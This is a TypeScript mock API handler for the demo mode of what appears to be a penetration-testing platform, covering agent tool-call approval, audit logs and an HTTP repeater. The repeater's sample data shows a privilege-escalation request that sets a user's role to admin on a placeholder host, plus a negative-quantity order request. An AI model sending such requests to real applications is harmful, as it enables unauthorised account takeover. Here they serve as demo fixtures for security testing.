    const items = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const running = mockRetests.some(
      (item) => item.conversation_id === Number(seg[1]) && ["pending", "running"].includes(item.status),
    );
    return { items, cursor: items.length ? items[items.length - 1].seq : 0, running };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && seg.length === 4) {
    const msgs = mockRetestMessages[Number(seg[1])] ?? D.conversationMessages[Number(seg[1])] ?? [];
    const a = msgs.find((x) => x.seq === Number(seg[3]));
    return { detail: a?.detail ?? a?.summary ?? "" };
  }
  if (seg[0] === "conversations" && seg[2] === "messages" && m === "POST") return { status: "ok" };
  if (seg[0] === "conversations" && seg[2] === "stop") {
    stopMockRetest(Number(seg[1]));
    return { status: "stopped" };
  }

  // ── tools ──
  if (path === "/tools" && m === "GET") return { tools: D.tools };
  if (path === "/tools/custom" && m === "POST") return { key: String(b.key ?? "custom-tool") };
  if (path === "/tools/custom/test") return { output: "（demo）工具执行输出示例。", is_error: false };

  // ── mcp ──
  if (path === "/mcp" && m === "GET") return { servers: D.mcpServers };
  if (path === "/mcp" && m === "POST") return { id: 3 };
  if (seg[0] === "mcp" && seg[2] === "tools") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg[2] === "refresh") return { tools: D.mcpToolsById[Number(seg[1])] ?? [] };
  if (seg[0] === "mcp" && seg.length === 2 && m === "DELETE") return { deleted: Number(seg[1]) };

  // ── scopesentry（demo：未配置）──
  if (path === "/sync/scopesentry/status")
    return { exists: false, configured: false, enabled: false, reachable: false, tools: [] };
  if (path === "/sync/scopesentry/projects") return { projects: [], tag: {} };
  if (path === "/sync/scopesentry/tasks") return { tasks: [] };
  if (path === "/sync/scopesentry/sync") return { synced: {}, companies: null, warnings: null, errors: null };

  // ── skills ──
  if (path === "/skills" && m === "GET") return { skills: D.skills };
  if (path === "/skills/missing") return { missing: D.missingSkills };
  if (seg[0] === "skills" && seg[2] === "usage") return { calls: D.skillCalls };
  if (path === "/skills" && m === "POST") return { name: String(b.name ?? "new-skill") };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length === 3) return { files: ["SKILL.md"] };
  if (seg[0] === "skills" && seg[2] === "files" && seg.length >= 4)
    return { content: "# SKILL.md\n\n（demo）这是该 skill 的说明文件示例。", file: seg.slice(3).join("/") };

  // ── visibility ──
  if (seg[0] === "visibility" && m === "GET") return { agents: [] };

  // ── governance audit log ──
  if (path === "/governance/audit-events" && m === "GET") {
    const rt = q.get("resource_type") || "";
    const rid = q.get("resource_id") || "";
    const act = q.get("action") || "";
    const actor = (q.get("actor") || "").toLowerCase();
    const fromMs = q.get("from") ? Date.parse(q.get("from")!) : Number.NaN;
    const toMs = q.get("to") ? Date.parse(q.get("to")!) : Number.NaN;
    const toBeforeMs = q.get("to_before") ? Date.parse(q.get("to_before")!) : Number.NaN;
    const filtered = mockGovernanceAuditEvents.filter((ev) => {
      if (rt && ev.resource_type !== rt) return false;
      if (rid && ev.resource_id !== rid) return false;
      if (act && ev.action !== act) return false;
      if (actor && !ev.actor.toLowerCase().includes(actor)) return false;
      const evMs = Date.parse(ev.decided_at);
      if (!Number.isNaN(fromMs) && evMs < fromMs) return false;
      if (!Number.isNaN(toMs) && evMs > toMs) return false;
      if (!Number.isNaN(toBeforeMs) && evMs >= toBeforeMs) return false;
      return true;
    });
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      events: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
  }

  // ── asset intercept rules ──
  if (path === "/asset-intercept/rules" && m === "GET") return { rules: mockAssetInterceptRules };
  if (path === "/asset-intercept/rules" && m === "POST") {
    const nextId = Math.max(0, ...mockAssetInterceptRules.map((r) => r.id)) + 1;
    const now = new Date().toISOString();
    const created = {
      id: nextId,
      enabled: b.enabled !== undefined ? Boolean(b.enabled) : true,
      kind: String(b.kind ?? "fuzzy_domain"),
      pattern: String(b.pattern ?? ""),
      note: String(b.note ?? ""),
      builtin: false,
      status: "active" as const,
      revoked_at: undefined,
      revoked_by: undefined,
      revocation_reason: undefined,
      created_at: now,
      updated_at: now,
    };
    mockAssetInterceptRules.push(created);
    mockGovernanceAuditEvents.unshift({
      id: Date.now(),
      event_id: `evt-mock-${Date.now()}`,
      resource_type: "asset_intercept_rule",
      resource_id: String(nextId),
      action: "rule.created",
      actor: "ARTEX",
      actor_role: "admin",
      decided_at: now,
      reason: String(b.reason ?? ""),
      before_snapshot: null,
      after_snapshot: created,
    });
    return created;
  }
  if (seg[0] === "asset-intercept" && seg[1] === "rules" && seg[3] === "revoke" && m === "POST") {
    const id = Number(seg[2]);
    const rule = mockAssetInterceptRules.find((r) => r.id === id);
    if (!rule) throw new Error("规则不存在");
    if (!String(b.reason ?? "").trim()) throw new Error("撤销规则必须填写变更原因");
    const before = structuredClone(rule);
    const now = new Date().toISOString();
    rule.status = "revoked";
    rule.enabled = false;
    rule.revoked_at = now;
    rule.revoked_by = "ARTEX";
    rule.revocation_reason = String(b.reason).trim();
    rule.updated_at = now;
    mockGovernanceAuditEvents.unshift({
      id: Date.now(),
      event_id: `evt-mock-${Date.now()}`,
      resource_type: "asset_intercept_rule",
      resource_id: String(id),
      action: "rule.revoked",
      actor: "ARTEX",
      actor_role: "admin",
      decided_at: now,
      reason: rule.revocation_reason,
      before_snapshot: before,
      after_snapshot: structuredClone(rule),
    });
    return { deleted: id, revoked: true, rule };
  }
  if (seg[0] === "asset-intercept" && seg[1] === "rules" && seg[3] === "toggle" && m === "POST") {
    const id = Number(seg[2]);
    const rule = mockAssetInterceptRules.find((r) => r.id === id);
    if (!rule) throw new Error("规则不存在");
    if (rule.builtin && !b.enabled && !String(b.reason ?? "").trim()) {
      throw new Error("停用内置保护规则必须填写变更原因");
    }
    const before = structuredClone(rule);
    rule.enabled = !!b.enabled;
    rule.updated_at = new Date().toISOString();
    mockGovernanceAuditEvents.unshift({
      id: Date.now(),
      event_id: `evt-mock-${Date.now()}`,
      resource_type: "asset_intercept_rule",
      resource_id: String(id),
      action: "rule.toggled",
      actor: "ARTEX",
      actor_role: "admin",
      decided_at: rule.updated_at,
      reason: String(b.reason ?? "").trim(),
      before_snapshot: before,
      after_snapshot: structuredClone(rule),
    });
    return { ok: true, enabled: rule.enabled };
  }

  // ── intercept ──
  if (path === "/intercept/rules" && m === "GET") return { rules: mockInterceptRules };
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "revoke" && m === "POST") {
    const id = Number(seg[2]);
    const rule = mockInterceptRules.find((r) => r.id === id);
    if (!rule) throw new Error("规则不存在");
    if (!String(b.reason ?? "").trim()) throw new Error("撤销规则必须填写变更原因");
    const before = structuredClone(rule);
    const now = new Date().toISOString();
    rule.status = "revoked";
    rule.enabled = false;
    rule.revoked_at = now;
    rule.revoked_by = "ARTEX";
    rule.revocation_reason = String(b.reason).trim();
    rule.updated_at = now;
    mockGovernanceAuditEvents.unshift({
      id: Date.now(),
      event_id: `evt-mock-${Date.now()}`,
      resource_type: "intercept_rule",
      resource_id: String(id),
      action: "rule.revoked",
      actor: "ARTEX",
      actor_role: "admin",
      decided_at: now,
      reason: rule.revocation_reason,
      before_snapshot: before,
      after_snapshot: structuredClone(rule),
    });
    return { deleted: id, revoked: true, rule };
  }
  if (seg[0] === "intercept" && seg[1] === "rules" && seg[3] === "toggle") {
    const id = Number(seg[2]);
    const rule = mockInterceptRules.find((r) => r.id === id);
    if (rule) {
      const before = structuredClone(rule);
      rule.enabled = b.enabled !== undefined ? Boolean(b.enabled) : true;
      mockGovernanceAuditEvents.unshift({
        id: Date.now(),
        event_id: `evt-mock-${Date.now()}`,
        resource_type: "intercept_rule",
        resource_id: String(id),
        action: "rule.toggled",
        actor: "ARTEX",
        actor_role: "admin",
        decided_at: new Date().toISOString(),
        reason: String(b.reason ?? "").trim(),
        before_snapshot: before,
        after_snapshot: structuredClone(rule),
      });
    }
    return { ok: true, enabled: b.enabled ?? true };
  }
  if (path === "/intercept/pending" && m === "GET")
    return { pending: mockInterceptHistory.filter((r) => r.status === "pending") };
  if (seg[0] === "intercept" && seg[1] === "pending" && seg[3] === "decide") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id) ?? mockInterceptPending.find((r) => r.id === id);
    if (row?.status !== "pending") throw new Error("审批已处理或不存在，请刷新记录");
    if (b.decision !== "allowed" && b.decision !== "denied") throw new Error("无效审批动作");
    const rationale = typeof b.rationale === "string" ? b.rationale.trim() : "";
    if (!rationale) throw new Error("rationale 不能为空");
    if (Array.from(rationale).length > 1000) throw new Error("rationale 长度不能超过 1000 个字符");
    const resolutionType = b.decision === "allowed" ? "human_approved" : "human_denied";
    row.status = b.decision;
    row.decided_at = new Date().toISOString();
    row.resolution_type = resolutionType;
    row.decided_by = "ARTEX";
    row.decided_by_role = "admin";
    row.rationale = rationale;
    row.decision_justification = rationale;
    const detail = mockInterceptDetails[id];
    if (detail) {
      detail.effective_action = b.decision === "allowed" ? "allow" : "deny";
      detail.decision_reason = rationale;
      detail.resolution_type = resolutionType;
      detail.decided_by = "ARTEX";
      detail.rationale = rationale;
      detail.execution_status = b.decision === "allowed" ? "unknown" : "not_executed";
      detail.output = b.decision === "allowed" ? "演示模式未执行工具。" : "";
    }
    return {
      ok: true,
      decision: b.decision,
      decided_by: "ARTEX",
      decided_by_role: "admin",
      rationale,
      decision_justification: rationale,
    };
  }
  if (seg[0] === "intercept" && seg[1] === "history" && seg.length === 3) {
    const row = mockInterceptHistory.find((r) => r.id === Number(seg[2]));
    if (!row) throw new Error("审批记录不存在");
    return { ...row, audit: mockInterceptDetails[row.id] ?? null };
  }
  if (seg[0] === "intercept" && seg[1] === "pending" && seg.length === 3 && m === "GET") {
    const id = Number(seg[2]);
    const row = mockInterceptHistory.find((r) => r.id === id);
    if (row) return row;
    const pending = mockInterceptPending.find((p) => p.id === id);
    if (pending) return { conv_title: "", conv_agent_key: "", rule_name: "", ...pending };
    throw new Error("not found");
  }
  if (path === "/intercept/history" || (seg[0] === "intercept" && seg[1] === "task")) {
    const status = q.get("status") || "";
    const decisionSource = q.get("decision_source") || "";
    const resolutionType = q.get("resolution_type") || "";
    const toolName = (q.get("tool_name") || "").trim();
    const decidedBy = (q.get("decided_by") || "").trim();
    const from = (q.get("from") || "").trim();
    const to = (q.get("to") || "").trim();
    if (status && !["pending", "allowed", "denied", "timeout"].includes(status)) throw new Error("无效审批状态");
    if (decisionSource && !["model", "rule", "unknown"].includes(decisionSource)) throw new Error("无效判定来源");
    if (
      resolutionType &&
      !["human_approved", "human_denied", "auto_allowed", "auto_denied", "timeout", "canceled"].includes(resolutionType)
    ) {
      throw new Error("无效裁决类型");
    }
    const fromMs = from ? Date.parse(from) : Number.NaN;
    const toMs = to ? Date.parse(to) : Number.NaN;
    if (from && Number.isNaN(fromMs)) throw new Error("无效起始时间");
    if (to && Number.isNaN(toMs)) throw new Error("无效结束时间");
    const filtered = mockInterceptHistory.filter((row) => {
      const source =
        row.decision_source || (row.rule_id ? "rule" : row.reason?.startsWith("[模型]") ? "model" : "unknown");
      const createdMs = Date.parse(row.created_at);
      return (
        (seg[1] !== "task" || row.task_id === decodeURIComponent(seg[2])) &&
        (!status || row.status === status) &&
        (!decisionSource || source === decisionSource) &&
        (!resolutionType || row.resolution_type === resolutionType) &&
        (!toolName || row.tool_name === toolName) &&
        (!decidedBy || row.decided_by === decidedBy) &&
        (!from || (!Number.isNaN(createdMs) && createdMs >= fromMs)) &&
        (!to || (!Number.isNaN(createdMs) && createdMs <= toMs))
      );
    });
    const hasFilter = Boolean(status || decisionSource || resolutionType || toolName || decidedBy || from || to);
    if (!q.has("page") && !q.has("size") && !hasFilter) return { items: filtered, total: filtered.length };
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size),
      total: filtered.length,
      page,
      page_size: size,
    };
  }
  if (path === "/intercept/tool-config") return { enabled_tools: ["bash"] };
  if (path === "/intercept/judge" && m === "GET")
    return {
      enabled: false,
      profile_id: 0,
      prompt: "",
      timeout_seconds: 15,
      fail_action: "allow",
      ask_timeout_seconds: 300,
      ask_timeout_action: "deny",
    };
  if (path === "/intercept/judge" && m === "PUT") return { ok: true };
  if (path === "/intercept/judge/usage" && m === "GET")
    return {
      calls: 0,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
      daily: [],
    };

  // ── 旁路提问(/btw)：demo 无旁路会话 ──
  // 必须显式命中：路径以 s 结尾会被下面的读兜底判成集合返回 []，items 就成了 undefined。
  if (seg.at(-1) === "side-questions") {
    if (m === "GET") return { items: [], current: null, next_cursor: 0, snapshot: null };
    if (m === "POST") throw new Error("演示模式不支持旁路提问");
  }

  // ── 写操作兜底：成功但不落库 ──
  if (["POST", "PUT", "PATCH", "DELETE"].includes(m)) return { ok: true };

  // ── 读兜底：集合类给 []，其余 {} ──
  return /(\/(tasks|profiles|conversations|rules|history|projects|tokens|agents|servers|skills|tools|findings|intents)s?$)|s$/.test(
    path,
  )
    ? []
    : {};
}

interface MockRepeaterTab {
  id: number;
  owner: string;
  name: string;
  method: string;
  scheme: "http" | "https";
  host: string;
  port: number;
  raw_request: string;
  tls_verify: boolean;
  follow_redirects: boolean;
  auto_content_length: boolean;
  record_traffic: boolean;
  last_status: number;
  last_latency_ms: number;
  last_resp_bytes: number;
  position: number;
  created_at: string;
  updated_at: string;
}

interface MockRepeaterHistory {
  id: number;
  tab_id: number;
  seq: number;
  scheme: "http" | "https";
  host: string;
  port: number;
  method: string;
  url: string;
  raw_request: string;
  raw_response: string;
  status: number;
  status_text: string;
  latency_ms: number;
  req_bytes: number;
  resp_bytes: number;
  recorded_traffic_id?: string;
  error?: string;
  created_at: string;
}

let nextMockRepeaterTabId = 4;
let nextMockRepeaterHistoryId = 10;

const mockRepeaterTabs: MockRepeaterTab[] = [
  {
    id: 1,
    owner: "usr-mock-admin",
    name: "/api/v1/orders",
    method: "POST",
    scheme: "https",
    host: "app.target.internal",
    port: 443,
    raw_request:
      'POST /api/v1/orders HTTP/1.1\r\nHost: app.target.internal:443\r\nContent-Type: application/json\r\nContent-Length: 31\r\n\r\n{"order_id": 1001, "qty": -1}',
    tls_verify: false,
    follow_redirects: false,
    auto_content_length: true,
    record_traffic: true,
    last_status: 403,
    last_latency_ms: 98,
    last_resp_bytes: 412,
    position: 0,
    created_at: "2024-05-16T14:25:00Z",
    updated_at: "2024-05-16T14:28:00Z",
  },
  {
    id: 2,
    owner: "usr-mock-admin",
    name: "/api/v1/users/role",
    method: "POST",
    scheme: "https",
    host: "app.target.internal",
    port: 443,
    raw_request:
      'POST /api/v1/users/role HTTP/1.1\r\nHost: app.target.internal:443\r\nAuthorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDQ2Iiwicm9sZSI6InVzZXIifQ.8xK2mP\r\nContent-Type: application/json\r\nX-Request-ID: 9f82b1c4-7a3e-4d1a-9c2b-1102a8f4e210\r\nContent-Length: 38\r\n\r\n{\n  "user_id": 42,\n  "role": "admin"\n}',
    tls_verify: false,
    follow_redirects: false,
    auto_content_length: true,
    record_traffic: true,
    last_status: 200,
    last_latency_ms: 142,
    last_resp_bytes: 1843,
    position: 1,
    created_at: "2024-05-16T14:29:00Z",
    updated_at: "2024-05-16T14:32:08Z",
  },
  {
    id: 3,
    owner: "usr-mock-admin",
    name: "/api/v1/export",
    method: "GET",
    scheme: "https",
    host: "app.target.internal",
    port: 443,
    raw_request: "GET /api/v1/export?format=csv HTTP/1.1\r\nHost: app.target.internal:443\r\nAccept: text/csv\r\n\r\n",
    tls_verify: false,
    follow_redirects: false,
    auto_content_length: true,
    record_traffic: true,
    last_status: 200,
    last_latency_ms: 64,
    last_resp_bytes: 920,
    position: 2,
    created_at: "2024-05-16T14:20:00Z",
    updated_at: "2024-05-16T14:22:10Z",
  },
];

const mockRepeaterHistory: Record<number, MockRepeaterHistory[]> = {
  2: [
    {
      id: 3,
      tab_id: 2,
      seq: 3,
      scheme: "https",
      host: "app.target.internal",
      port: 443,
      method: "POST",
      url: "https://app.target.internal:443/api/v1/users/role",
      raw_request: mockRepeaterTabs[1].raw_request,
      raw_response:
        'HTTP/1.1 200 OK\r\nDate: Thu, 16 May 2024 14:32:08 GMT\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: 214\r\nX-Request-ID: 9f82b1c4-7a3e-4d1a-9c2b-1102a8f4e210\r\nCache-Control: no-store\r\n\r\n{\n  "status": "success",\n  "message": "User role updated",\n  "data": {\n    "user_id": 42,\n    "previous_role": "viewer",\n    "current_role": "admin",\n    "updated_at": "2024-05-16T14:32:08Z"\n  }\n}',
      status: 200,
      status_text: "200 OK",
      latency_ms: 142,
      req_bytes: 286,
      resp_bytes: 1843,
      recorded_traffic_id: "mock-rep-3",
      created_at: "2024-05-16T14:32:08Z",
    },
    {
      id: 2,
      tab_id: 2,
      seq: 2,
      scheme: "https",
      host: "app.target.internal",
      port: 443,
      method: "POST",
      url: "https://app.target.internal:443/api/v1/users/role",
      raw_request:
        'POST /api/v1/users/role HTTP/1.1\r\nHost: app.target.internal:443\r\nContent-Type: application/json\r\nContent-Length: 38\r\n\r\n{\n  "user_id": 42,\n  "role": "admin"\n}',
      raw_response:
        'HTTP/1.1 403 Forbidden\r\nDate: Thu, 16 May 2024 14:31:45 GMT\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: 62\r\n\r\n{\n  "status": "error",\n  "message": "Insufficient privileges"\n}',
      status: 403,
      status_text: "403 Forbidden",
      latency_ms: 98,
      req_bytes: 174,
      resp_bytes: 412,
      recorded_traffic_id: "mock-rep-2",
      created_at: "2024-05-16T14:31:45Z",
    },
    {
      id: 1,
      tab_id: 2,
      seq: 1,
      scheme: "https",
      host: "app.target.internal",
      port: 443,
      method: "POST",
      url: "https://app.target.internal:443/api/v1/users/role",
      raw_request:
        'POST /api/v1/users/role HTTP/1.1\r\nHost: app.target.internal:443\r\nContent-Type: application/json\r\nContent-Length: 39\r\n\r\n{\n  "user_id": 42,\n  "role": "editor"\n}',
      raw_response:
        'HTTP/1.1 403 Forbidden\r\nDate: Thu, 16 May 2024 14:30:12 GMT\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: 62\r\n\r\n{\n  "status": "error",\n  "message": "Insufficient privileges"\n}',
      status: 403,
      status_text: "403 Forbidden",
      latency_ms: 105,
      req_bytes: 175,
      resp_bytes: 412,
      recorded_traffic_id: "mock-rep-1",
      created_at: "2024-05-16T14:30:12Z",
    },
  ],
};

function handleMockRepeater(m: string, path: string, b: Record<string, unknown>): unknown {
  if (path === "/traffic/repeater/tabs" && m === "GET") {
    return { tabs: structuredClone(mockRepeaterTabs) };
  }
  if (path === "/traffic/repeater/tabs" && m === "POST") {
    const now = new Date().toISOString();
    const tab: MockRepeaterTab = {
      id: nextMockRepeaterTabId++,
      owner: "usr-mock-admin",
      name: String(b.name ?? "新建重放").trim() || "新建重放",
      method: String(b.method ?? "GET").toUpperCase(),
      scheme: b.scheme === "http" ? "http" : "https",
      host: String(b.host ?? "app.target.internal"),
      port: Number(b.port ?? 443) || 443,
      raw_request: String(b.raw_request ?? "GET / HTTP/1.1\r\nHost: app.target.internal:443\r\nAccept: */*\r\n\r\n"),
      tls_verify: Boolean(b.tls_verify ?? false),
      follow_redirects: Boolean(b.follow_redirects ?? false),
      auto_content_length: b.auto_content_length !== false,
      record_traffic: b.record_traffic !== false,
      last_status: 0,
      last_latency_ms: 0,
      last_resp_bytes: 0,
      position: mockRepeaterTabs.length,
      created_at: now,
      updated_at: now,
    };
    mockRepeaterTabs.push(tab);
    return structuredClone(tab);
  }
  if (path === "/traffic/repeater/from-traffic" && m === "POST") {
    const now = new Date().toISOString();
    const tab: MockRepeaterTab = {
      id: nextMockRepeaterTabId++,
      owner: "usr-mock-admin",
      name: String(b.name ?? "/api/v1/captured"),
      method: "POST",
      scheme: "https",
      host: "app.target.internal",
      port: 443,
      raw_request:
        'POST /api/v1/captured HTTP/1.1\r\nHost: app.target.internal:443\r\nContent-Type: application/json\r\nContent-Length: 17\r\n\r\n{"from":"traffic"}',
      tls_verify: false,
      follow_redirects: false,
      auto_content_length: true,
      record_traffic: true,
      last_status: 0,
      last_latency_ms: 0,
      last_resp_bytes: 0,
      position: mockRepeaterTabs.length,
      created_at: now,
      updated_at: now,
    };
    mockRepeaterTabs.push(tab);
    return { tab: structuredClone(tab), truncated: false };
  }
  if (path === "/traffic/repeater/from-evidence" && m === "POST") {
    const now = new Date().toISOString();
    const tab: MockRepeaterTab = {
      id: nextMockRepeaterTabId++,
      owner: "usr-mock-admin",
      name: String(b.name ?? `/api/v1/evidence/${String(b.binding_id ?? "1")}`),
      method: "POST",
      scheme: "https",
      host: "app.target.internal",
      port: 443,
      raw_request:
        'POST /api/v1/users/role HTTP/1.1\r\nHost: app.target.internal:443\r\nContent-Type: application/json\r\nContent-Length: 28\r\n\r\n{"user_id":42,"role":"admin"}',
      tls_verify: false,
      follow_redirects: false,
      auto_content_length: true,
      record_traffic: true,
      last_status: 0,
      last_latency_ms: 0,
      last_resp_bytes: 0,
      position: mockRepeaterTabs.length,
      created_at: now,
      updated_at: now,
    };
    mockRepeaterTabs.push(tab);
    return { tab: structuredClone(tab), truncated: false };
  }
  const tabMatch = path.match(/^\/traffic\/repeater\/tabs\/(\d+)(?:\/(duplicate|history|send))?/);
  if (tabMatch) {
    const id = Number(tabMatch[1]);
    const sub = tabMatch[2];
    const idx = mockRepeaterTabs.findIndex((t) => t.id === id);
    if (idx < 0) throw new Error("重放会话不存在");
    const tab = mockRepeaterTabs[idx];
    if (!sub && m === "PATCH") {
      Object.assign(tab, b, { updated_at: new Date().toISOString() });
      return structuredClone(tab);
    }
    if (!sub && m === "DELETE") {
      mockRepeaterTabs.splice(idx, 1);
      delete mockRepeaterHistory[id];
      return { deleted: 1 };
    }
    if (sub === "duplicate" && m === "POST") {
      const copy: MockRepeaterTab = {
        ...structuredClone(tab),
        id: nextMockRepeaterTabId++,
        name: `${tab.name} (副本)`,
        last_status: 0,
        last_latency_ms: 0,
        last_resp_bytes: 0,
        position: mockRepeaterTabs.length,
        updated_at: new Date().toISOString(),
      };
      mockRepeaterTabs.push(copy);
      return structuredClone(copy);
    }
    if (sub === "history" && m === "GET") {
      return { history: structuredClone(mockRepeaterHistory[id] ?? []) };
    }
    if (sub === "send" && m === "POST") {
      const rawReq = String(b.raw_request ?? tab.raw_request);
      const list = mockRepeaterHistory[id] ?? [];
      const nextSeq = (list[0]?.seq ?? 0) + 1;
      const latency = 118 + ((nextSeq * 17) % 45);
      const rawResp = `HTTP/1.1 200 OK\r\nDate: ${new Date().toUTCString()}\r\nContent-Type: application/json; charset=utf-8\r\nX-Repeater-Seq: ${nextSeq}\r\n\r\n{\n  "status": "success",\n  "seq": ${nextSeq},\n  "message": "Replay executed"\n}`;
      const entry: MockRepeaterHistory = {
        id: nextMockRepeaterHistoryId++,
        tab_id: id,
        seq: nextSeq,
        scheme: b.scheme === "http" ? "http" : tab.scheme,
        host: String(b.host ?? tab.host),
        port: Number(b.port ?? tab.port) || tab.port,
        method: rawReq.split(/\s+/, 1)[0]?.toUpperCase() || tab.method,
        url: `${tab.scheme}://${tab.host}:${tab.port}${tab.name.startsWith("/") ? tab.name : "/"}`,
        raw_request: rawReq,
        raw_response: rawResp,
        status: 200,
        status_text: "200 OK",
        latency_ms: latency,
        req_bytes: rawReq.length,
        resp_bytes: rawResp.length,
        recorded_traffic_id: `mock-rep-${nextSeq}`,
        created_at: new Date().toISOString(),
      };
      mockRepeaterHistory[id] = [entry, ...list];
      tab.raw_request = rawReq;
      tab.last_status = 200;
      tab.last_latency_ms = latency;
      tab.last_resp_bytes = rawResp.length;
      tab.updated_at = entry.created_at;
      return { entry: structuredClone(entry), tab: structuredClone(tab), truncated: false };
    }
  }
  if (/^\/traffic\/repeater\/history\/\d+\/bind-finding$/.test(path) && m === "POST") {
    return { finding_id: String(b.finding_id ?? "1"), version: 1, report_version: 1, bindings: [] };
  }
  return {};
}
